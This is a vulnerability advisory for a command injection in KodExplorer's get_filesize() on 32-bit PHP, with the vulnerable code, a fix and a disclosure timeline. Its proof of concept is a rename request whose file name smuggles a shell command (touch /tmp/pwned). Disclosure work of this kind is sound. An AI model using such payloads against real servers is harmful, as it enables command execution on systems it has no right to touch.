# (OS Command Injection) KodExplorer get_filesize() runs file names through the shell on 32-bit PHP builds

**Product:** KodExplorer (https://github.com/kalcaddle/KodExplorer)
**Affected versions:** <= 4.56 (master, commit 4145dc1; the latest tagged release is 4.55)
**Fixed:** not fixed at the time of publication
**CWE:** Improper Neutralization of Special Elements used in an OS Command (CWE-78)
**CVSS 3.1:** 7.5 (AV:N/AC:H/PR:L/UI:N/S:U/C:H/I:H/A:H)
**Credit:** Nathan Lima (M4ru-0x03)

## Summary

`get_filesize()`, the fallback used to read a file's size on a 32-bit PHP build, builds a shell command by interpolating the file path into a double quoted argument with no escaping and runs it with `exec()`. On Linux, KodExplorer's path normalization (`path_filter()`) does nothing, so an authenticated user can create or rename a file with shell metacharacters in its name. Listing the folder that contains it runs the injected command as the web server user. The branch is only reached when `PHP_INT_SIZE < 8` (32-bit PHP).

## Details

`app/function/file.function.php`:

    function get_filesize($path){
        if(PHP_INT_SIZE >= 8 ){ //64bit
            return (float)(abs(sprintf("%u",@filesize($path))));
        }
        ...
        }else if ($exec_works){
            $cmd = ($iswin) ? "for %F in (\"$path\") do @echo %~zF" : "stat -c%s \"$path\"";
            @exec($cmd, $output);

    function path_filter($path){
        if(strtoupper(substr(PHP_OS, 0,3)) != 'WIN'){
            return $path;
        }
        ...
    }

The file info helper calls `get_filesize($path)` for every entry the explorer view lists.

## Proof of concept

Preconditions: KodExplorer on a 32-bit PHP build, Linux or macOS, an authenticated account that can create or rename files. Based on source analysis; not run on a 32-bit build.

    POST /?explorer/pathRname
    rename_from=note.txt&rename_to=x"; touch /tmp/pwned; echo "

Then load the folder in the explorer view. The command becomes:

    stat -c%s "x"; touch /tmp/pwned; echo ""

and `touch /tmp/pwned` runs as the web server user. Any other command can replace it.

## Impact

An authenticated user who can create or rename a file runs arbitrary operating system commands as the web server user on 32-bit PHP deployments. 64-bit builds are not affected.

## Fix

    $safePath = escapeshellarg($path);
    $cmd = ($iswin) ? "for %F in ($safePath) do @echo %~zF" : "stat -c%s $safePath";

## Timeline

- 2026-12-15: opened an issue (kalcaddle/kodbox#451) asking for a private security contact for both projects, without details.
- 2026-12-21: the maintainer answered with an email address and closed the issue. No fix was available.
- 2026-12-21: advisory published.
